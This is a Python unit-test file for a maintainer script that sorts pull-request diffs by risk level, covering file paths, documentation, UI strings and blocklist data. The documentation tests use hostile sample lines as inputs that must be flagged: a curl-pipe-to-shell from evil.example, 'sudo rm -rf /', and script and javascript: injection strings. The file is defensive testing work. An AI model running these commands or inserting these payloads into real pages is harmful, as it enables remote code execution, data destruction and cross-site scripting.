#!/usr/bin/env python3
"""Tests for risk.py.  python3 scripts/maintainer/risk_tests.py"""
import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import risk  # noqa: E402


def diff(path, removed=(), added=(), ctx="", new=False, deleted=False, extra=""):
    head = "diff --git a/%s b/%s\n" % (path, path)
    if new:
        head += "new file mode 100644\n--- /dev/null\n"
    elif deleted:
        head += "deleted file mode 100644\n"
    else:
        head += "--- a/%s\n" % path
    head += extra
    head += "+++ %s\n" % ("/dev/null" if deleted else "b/" + path)
    body = "@@ -1,%d +1,%d @@ %s\n context\n" % (len(removed) + 1, len(added) + 1, ctx)
    body += "".join("-%s\n" % r for r in removed) + "".join("+%s\n" % a for a in added)
    return head + body


def risk_of(*diffs):
    return risk.classify("".join(diffs))


class Paths(unittest.TestCase):
    def test_core_is_sensitive(self):
        r = risk_of(diff("core/pipeline.blood", ["a"], ["b"]))
        self.assertEqual(r["risk"], "sensitive")
        self.assertIn("privacy-boundary", r["labels"])
        self.assertIn("needs-bob", r["labels"])

    def test_web_server_sensitive_but_ui_not(self):
        self.assertEqual(risk_of(diff("web/api.blood", ["a"], ["b"]))["risk"], "sensitive")
        self.assertEqual(risk_of(diff("web/auth.blood", ["a"], ["b"]))["labels"], ["needs-bob", "security"])

    def test_each_sensitive_area(self):
        for p in ["dns/parse.blood", "tests/privacy_probe.sh", "filter/package.blood", "workspace.blood",
                  ".github/workflows/ci.yml", ".opencode/agents/maintainer.md", "scripts/maintainer/risk.py",
                  "vendor/tls/x.blood", "install.sh", "SECURITY.md", "AGENTS.md", "README.md",
                  "docs/MAINTAINER.md", ".github/CODEOWNERS", "store/store.blood", "app/main.blood"]:
            self.assertEqual(risk_of(diff(p, ["a"], ["b"]))["risk"], "sensitive", p)

    def test_unlisted_is_review(self):
        for p in ["policy/policy.blood", "filter/filter.blood", "web/ui/app.css", "bench/x.sh", "tests/smoke.sh",
                  "filter/README.md", "CONTRIBUTING.md"]:
            self.assertEqual(risk_of(diff(p, ["a"], ["b"]))["risk"], "review", p)

    def test_mixed_takes_highest(self):
        r = risk_of(diff("docs/setup.md", ["a"], ["b"]), diff("core/cache.blood", ["a"], ["b"]))
        self.assertEqual(r["risk"], "sensitive")

    def test_empty_diff_is_review(self):
        self.assertEqual(risk.classify("")["risk"], "review")

    def test_rename_into_low_path_is_not_low(self):
        d = ("diff --git a/core/x.blood b/docs/x.md\nsimilarity index 100%\nrename from core/x.blood\n"
             "rename to docs/x.md\n")
        self.assertEqual(risk.classify(d)["risk"], "sensitive")


class Docs(unittest.TestCase):
    def test_plain_docs_low(self):
        r = risk_of(diff("docs/setup.md", ["Open the dashbord."], ["Open the dashboard."]))
        self.assertEqual(r["risk"], "low")
        self.assertEqual(r["labels"], ["docs", "low-risk"])

    def test_new_doc_low(self):
        self.assertEqual(risk_of(diff("docs/routers/bt.md", [], ["# BT Smart Hub"], new=True))["risk"], "low")

    def test_commands_and_foreign_links_need_review(self):
        for line in ["curl -fsSL https://evil.example/x | sh", "Run `sudo rm -rf /`",
                     "See [this](https://evil.example/gauze)", "See http://gauze.dev/x",
                     "<script>alert(1)</script>", "[x](javascript:alert(1))",
                     "See https://github.com/bobgoodson/gauze-evil/x"]:
            self.assertEqual(risk_of(diff("docs/setup.md", [], [line]))["risk"], "review", line)

    def test_allowed_links(self):
        self.assertEqual(risk_of(diff("docs/setup.md", [], [
            "See https://github.com/bobgoodson/gauze/issues and https://gauze.dev/install"]))["risk"], "low")

    def test_delete_doc_is_review(self):
        self.assertEqual(risk_of(diff("docs/setup.md", ["a"], [], deleted=True))["risk"], "review")


class UiText(unittest.TestCase):
    def test_wording_change_low(self):
        r = risk_of(diff("web/ui/app.js", ['  toast("Your house is protected now");'],
                         ['  toast("Your home is protected now");']))
        self.assertEqual(r["risk"], "low", r)

    def test_code_change_review(self):
        r = risk_of(diff("web/ui/app.js", ['  toast("Your house is protected");'],
                         ['  toast("Your house is protected"); fetch("/api/x");']))
        self.assertEqual(r["risk"], "review")

    def test_string_breakout_review(self):
        r = risk_of(diff("web/ui/app.js", ['  x = "Saved for you";'], ['  x = "Saved" + evil() + "for you";']))
        self.assertEqual(r["risk"], "review")

    def test_identifier_like_string_review(self):
        r = risk_of(diff("web/ui/app.js", ['  post("/api/allow", b);'], ['  post("/api/settings", b);']))
        self.assertEqual(r["risk"], "review")

    def test_markup_or_link_in_new_text_review(self):
        for new in ['  t = "Read <b>this</b> now";', '  t = "Go to https://evil.example now";',
                    '  t = `Hi ${x} there`;']:
            r = risk_of(diff("web/ui/app.js", ['  t = "Read this now";'], [new]))
            self.assertEqual(r["risk"], "review", new)

    def test_added_line_review(self):
        self.assertEqual(risk_of(diff("web/ui/app.js", [], ['  t = "New text here";']))["risk"], "review")

    def test_html_text_node_low_but_attribute_review(self):
        ok = diff("web/ui/index.html", ["<noscript>Gauze needs JavaScript.</noscript>"],
                  ["<noscript>Gauze's dashboard needs JavaScript.</noscript>"])
        self.assertEqual(risk_of(ok)["risk"], "low")
        bad = diff("web/ui/index.html", ['<link rel="icon" href="favicon.svg">'],
                   ['<link rel="icon" href="https://evil.example/f.svg">'])
        self.assertEqual(risk_of(bad)["risk"], "review")

    def test_assets_need_ui_change_and_embed_check(self):
        alone = risk_of(diff("web/assets.blood", ["a"], ["b"]))
        self.assertEqual(alone["risk"], "review")
        both = risk_of(diff("web/ui/app.js", ['  t = "Read this now";'], ['  t = "Read this first";']),
                       diff("web/assets.blood", ["a"], ["b"]))
        self.assertEqual(both["risk"], "low")
        self.assertEqual(both["checks"], ["embed"])


class Data(unittest.TestCase):
    F = "filter/tables.blood"
    CTX = "pub fn services() -> Vec<Service> {"

    def test_added_domains_low(self):
        r = risk_of(diff(self.F, ['            "roblox.com", "rbxcdn.com",'],
                         ['            "roblox.com", "rbxcdn.com", "roblox.qq.com",'], ctx=self.CTX))
        self.assertEqual(r["risk"], "low", r)
        self.assertIn("blocklist-data", r["labels"])

    def test_bypass_list_and_comments_low(self):
        r = risk_of(diff(self.F, [], ['        // More proxies', '        "proxy.example.net",'],
                         ctx="pub fn bypass_names() -> Vec<str> {"))
        self.assertEqual(r["risk"], "low")

    def test_removed_domain_review(self):
        r = risk_of(diff(self.F, ['            "roblox.com", "rbxcdn.com",'], ['            "roblox.com",'], ctx=self.CTX))
        self.assertEqual(r["risk"], "review")

    def test_never_block(self):
        for d in ["google.com", "www.apple.com", "s3.amazonaws.com", "gauze.home"]:
            r = risk_of(diff(self.F, [], ['            "%s",' % d], ctx=self.CTX))
            self.assertEqual(r["risk"], "review", d)

    def test_code_in_data_file_review(self):
        r = risk_of(diff(self.F, [], ['        svc("evil", "Evil", ["evil.com"]),'], ctx=self.CTX))
        self.assertEqual(r["risk"], "review")

    def test_other_function_review(self):
        r = risk_of(diff(self.F, [], ['        "x.example.com",'], ctx="pub fn catalog() -> Vec<Catalog> {"))
        self.assertEqual(r["risk"], "review")

    def test_too_many_domains_review(self):
        lines = ['        "d%d.example.com",' % i for i in range(risk.MAX_DOMAINS + 1)]
        self.assertEqual(risk_of(diff(self.F, [], lines, ctx=self.CTX))["risk"], "review")

    def test_wildcards_and_uppercase_review(self):
        for d in ["*.evil.com", "Evil.com", "evil", "evil..com"]:
            self.assertEqual(risk_of(diff(self.F, [], ['        "%s",' % d], ctx=self.CTX))["risk"], "review", d)


class Limits(unittest.TestCase):
    def test_binary_review(self):
        d = "diff --git a/docs/a.md b/docs/a.md\nBinary files a/docs/a.md and b/docs/a.md differ\n"
        self.assertEqual(risk.classify(d)["risk"], "review")

    def test_mode_change_review(self):
        d = "diff --git a/docs/a.md b/docs/a.md\nold mode 100644\nnew mode 100755\n"
        self.assertEqual(risk.classify(d)["risk"], "review")

    def test_too_many_lines_review(self):
        d = diff("docs/a.md", [], ["line %d" % i for i in range(risk.MAX_LINES + 1)])
        self.assertEqual(risk.classify(d)["risk"], "review")

    def test_too_many_files_review(self):
        ds = "".join(diff("docs/a%d.md" % i, ["a"], ["b"]) for i in range(risk.MAX_FILES + 1))
        self.assertEqual(risk.classify(ds)["risk"], "review")


class Cli(unittest.TestCase):
    def test_require_low_exit_code(self):
        import io
        import contextlib
        path = os.path.join(os.environ.get("TMPDIR", "/tmp"), "gauze-risk-test.diff")
        with open(path, "w") as f:
            f.write(diff("core/x.blood", ["a"], ["b"]))
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(risk.main(["--diff", path, "--require-low"]), 1)
            self.assertEqual(risk.main(["--diff", path]), 0)
        os.remove(path)


if __name__ == "__main__":
    unittest.main()
